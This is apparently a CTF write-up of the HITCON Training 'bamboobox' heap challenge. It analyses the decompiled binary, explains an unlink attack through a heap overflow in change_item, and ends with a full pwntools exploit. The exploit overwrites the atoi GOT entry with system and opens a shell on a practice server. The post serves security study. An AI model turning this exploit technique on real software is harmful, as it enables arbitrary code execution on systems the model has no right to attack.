---
title: "HITCON Training: Unlink in bamboobox"
description: ""
pubDatetime: 2026-02-11 12:28:00
tags: ["Heap","unlink","Pwn"]
categories: ['Heap']
---

## HITCON Training Lab - Unlink
### Checksec

```bash
# zer0ptr @ DESKTOP-FHEMUHT in ~/CTF-Pwn/heap/unlink/hitcontraining_unlink [15:14:56]
$ checksec bamboobox
[*] '/home/zer0ptr/CTF-Pwn/heap/unlink/hitcontraining_unlink/bamboobox'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

**NO PIE**

### Analysis

#### The `main` function

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  void (**v4)(void); // [rsp+8h] [rbp-18h]
  char buf[8]; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 v6; // [rsp+18h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stdin, 0, 2, 0);
  v4 = (void (**)(void))malloc(0x10u);
  *v4 = (void (*)(void))hello_message;
  v4[1] = (void (*)(void))goodbye_message;
  (*v4)();
  while ( 1 )
  {
    menu();
    read(0, buf, 8u);
    switch ( atoi(buf) )
    {
      case 1:
        show_item();
        break;
      case 2:
        add_item();
        break;
      case 3:
        change_item();
        break;
      case 4:
        remove_item();
        break;
      case 5:
        v4[1]();
        exit(0);
      default:
        puts("invaild choice!!!");
        break;
    }
  }
}
```

The decompiled `main` function shows how the menu handles input. Each selection passes through `atoi()`, which converts the input to an integer.

show_item:

```c
int show_item()
{
  int i; // [rsp+Ch] [rbp-4h]

  if ( !num )
    return puts("No item in the box");
  for ( i = 0; i <= 99; ++i )
  {
    if ( *((_QWORD *)&unk_6020C8 + 2 * i) )
      printf("%d : %s", i, *((const char **)&unk_6020C8 + 2 * i));
  }
  return puts(byte_401089);
}
```

1. There’s an off-by-one here, though unlink challenges rarely need it.
2. `&unk_6020c8` is the base of the items array in the BSS.

add_item:

```c
__int64 add_item()
{
  int i; // [rsp+4h] [rbp-1Ch]
  int v2; // [rsp+8h] [rbp-18h]
  char buf[8]; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 v4; // [rsp+18h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  if ( num > 99 )
  {
    puts("the box is full");
  }
  else
  {
    printf("Please enter the length of item name:");
    read(0, buf, 8u);
    v2 = atoi(buf);
    if ( !v2 )
    {
      puts("invaild length");
      return 0;
    }
    for ( i = 0; i <= 99; ++i )
    {
      if ( !*((_QWORD *)&unk_6020C8 + 2 * i) )
      {
        *((_DWORD *)&itemlist + 4 * i) = v2;
        *((_QWORD *)&unk_6020C8 + 2 * i) = malloc(v2);
        printf("Please enter the name of item:");
        *(_BYTE *)(*((_QWORD *)&unk_6020C8 + 2 * i) + (int)read(0, *((void **)&unk_6020C8 + 2 * i), v2)) = 0;
        ++num;
        return 0;
      }
    }
  }
  return 0;
}
```

`add_item` reads a length, `v2`, and searches for an empty slot in the BSS array at `0x6020c8`. If it finds one, it allocates `v2` bytes of payload and stores the address in that slot. It reads up to `v2` bytes for the item name. On line 30, `read` returns the number of bytes actually read. Adding that count to the start of the string gives the position where the function writes a null terminator.

change_item:

```c
unsigned __int64 change_item()
{
  int v1; // [rsp+4h] [rbp-2Ch]
  int v2; // [rsp+8h] [rbp-28h]
  char buf[16]; // [rsp+10h] [rbp-20h] BYREF
  char nptr[8]; // [rsp+20h] [rbp-10h] BYREF
  unsigned __int64 v5; // [rsp+28h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  if ( num )
  {
    printf("Please enter the index of item:");
    read(0, buf, 8u);
    v1 = atoi(buf);
    if ( *((_QWORD *)&unk_6020C8 + 2 * v1) )
    {
      printf("Please enter the length of item name:");
      read(0, nptr, 8u);
      v2 = atoi(nptr);
      printf("Please enter the new name of the item:");
      *(_BYTE *)(*((_QWORD *)&unk_6020C8 + 2 * v1) + (int)read(0, *((void **)&unk_6020C8 + 2 * v1), v2)) = 0;
    }
    else
    {
      puts("invaild index");
    }
  }
  else
  {
    puts("No item in the box");
  }
  return __readfsqword(0x28u) ^ v5;
}
```

`change_item` renames item `v1` using the same logic as `add_item`. This is where the heap overflow occurs. The supplied length can exceed the existing allocation, so the write can reach neighboring chunks.

remove_item:

```bash
unsigned __int64 remove_item()
{
  int v1; // [rsp+Ch] [rbp-14h]
  char buf[8]; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 v3; // [rsp+18h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  if ( num )
  {
    printf("Please enter the index of item:");
    read(0, buf, 8u);
    v1 = atoi(buf);
    if ( *((_QWORD *)&unk_6020C8 + 2 * v1) )
    {
      free(*((void **)&unk_6020C8 + 2 * v1));
      *((_QWORD *)&unk_6020C8 + 2 * v1) = 0;
      *((_DWORD *)&itemlist + 4 * v1) = 0;
      puts("remove successful!!");
      --num;
    }
    else
    {
      puts("invaild index");
    }
  }
  else
  {
    puts("No item in the box");
  }
  return __readfsqword(0x28u) ^ v3;
}
```

This function calls `free()`.



Here’s the sequence I used in this lab.

1. Set up the heap layout.
2. Construct a fake chunk.
3. fd/bk = ptr-0x18/ptr-0x10
4. Change `prev_size` and `size` in the next chunk.
5. Let unlink update the global pointer.
6. Update the GOT entry.
7. Leak the address, then get a shell.

> **Tracing the pointer updates during unlink**
>
> 1. FD = 0x2000 (fake_chunk.fd)
> 2. BK = 0x2008 (fake_chunk.bk)
> 3. FD->bk = BK → *(0x2000 + 0x18 = 0x2018) = 0x2008
> 4. BK->fd = FD → *(0x2008 + 0x10 = 0x2018) = 0x2000
> 5. The word at `0x2018` now holds `0x2000`. This changes `itemlist[0]`.

![](./images/hitcontraining-unlink/1.png)

#### EXP

```python
# -*- coding: utf-8 -*-

from pwn import *
from LibcSearcher import LibcSearcher
from time import sleep
import sys
context.arch = 'amd64'
context.log_level = "debug"


# io = process("./bamboobox")
io = remote('node5.buuoj.cn', 29958)

elf = ELF("./bamboobox")

def DEBUG():
    raw_input("DEBUG: ")
    gdb.attach(io)

def show():
    io.sendlineafter(b":", b"1")

def add(length, name):
    io.sendlineafter(b":", b"2")
    io.sendlineafter(b":", str(length).encode())
    io.sendafter(b":", name)

def change(idx, length, name):
    io.sendlineafter(b":", b"3")
    io.sendlineafter(b":", str(idx).encode())
    io.sendlineafter(b":", str(length).encode())
    io.sendafter(b":", name)

def remove(idx):
    io.sendlineafter(b":", b"4")
    io.sendlineafter(b":", str(idx).encode())

def exit():
    io.sendlineafter(b":", b"5")

if __name__ == "__main__":
    add(0x40, b'0' * 8)
    add(0x80, b'1' * 8)
    add(0x40, b'2' * 8)
    ptr = 0x6020c8

    fakeChunk = flat([0, 0x41, ptr - 0x18, ptr - 0x10, cyclic(0x20), 0x40, 0x90])
    change(0, 0x80, fakeChunk)
    remove(1)
    payload = flat([0, 0, 0x40, elf.got['atoi']])
    change(0, 0x80, payload)
    show()
    
    # Leak the address of atoi.
    atoi_addr = u64(io.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
    success("atoi_addr -> {:#x}".format(atoi_addr))
    
    # Identify the libc version with LibcSearcher.
    libc = LibcSearcher('atoi', atoi_addr)
    libc_base = atoi_addr - libc.dump('atoi')
    system_addr = libc_base + libc.dump('system')
    
    success("libc_base -> {:#x}".format(libc_base))
    success("system_addr -> {:#x}".format(system_addr))
    
    pause()

    change(0, 0x8, p64(system_addr))
    io.sendline(b'$0')

    io.interactive()
    io.close()
```



## References
- CTF-Wiki
	- [Unlink](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/unlink/#2014-hitcon-stkof)
- CSDN
  - [Unlink Explained in Plain English](https://hollk.blog.csdn.net/article/details/108481889?spm=1001.2014.3001.5502)
  - [Heap Overflows and Unlink in bamboobox](https://blog.csdn.net/fzucaicai/article/details/129705468)
- CNBlogs
  - [Unlink and HITCON 2014 stkof](https://www.cnblogs.com/lordtianqiyi/articles/16345374.html)
  - [Heap Chunks and the Mechanics of Unlink](https://www.cnblogs.com/nemuzuki/p/17286811.html)
- Blogs
  - [Pwn – Heap Unlink](https://iyheart.github.io/2024/10/11/CTFblog/PWN%E7%B3%BB%E5%88%97blog/Linux_pwn/2.%E5%A0%86%E7%B3%BB%E5%88%97/PWN%E5%A0%86unlink/)
  - [Heap Overflow Exploitation](https://jimi-lab.github.io/2025/08/18/%E5%A0%86%E6%BA%A2%E5%87%BA%E5%88%A9%E7%94%A8%E6%89%8B%E6%B3%95/)
  - [Heap Overflows and Unlink with a BUUCTF Example](https://www.nan0in27.cn/p/%E5%A0%86%E6%BA%A2%E5%87%BAunlink%E6%BC%8F%E6%B4%9E%E6%94%BB%E5%87%BBbuu%E4%B8%BE%E4%BE%8B/)
  - [Using Unlink in a Heap Overflow](https://zicai.github.io/wooyun_articles/drops/%E5%A0%86%E6%BA%A2%E5%87%BA%E7%9A%84unlink%E5%88%A9%E7%94%A8%E6%96%B9%E6%B3%95.html)
  - [CTF Writeup - HITCON CTF 2014 stkof or the "unexploitable" heap overflow ?](https://github.com/acama/acez.re/blob/main/CTF%20Writeup%20-%20HITCON%20CTF%202014%20stkof%20or%20the%20%22unexploitable%22%20heap%20overflow%20%3F.md)
- Xianzhi

  - [Getting Started with the Heap – Unlink and Common Challenges](https://xz.aliyun.com/news/5361)

- Kanxue

  - [Heap Study Notes – Unlink Attacks](https://bbs.kanxue.com/thread-289464.htm)

- Bilibili

  - [Star Alliance Security – Pwn Lesson 20, Unlink](https://www.bilibili.com/video/BV11q4y1E7E2?vd_source=03d433e8ec785208bc57517d4c340d73)
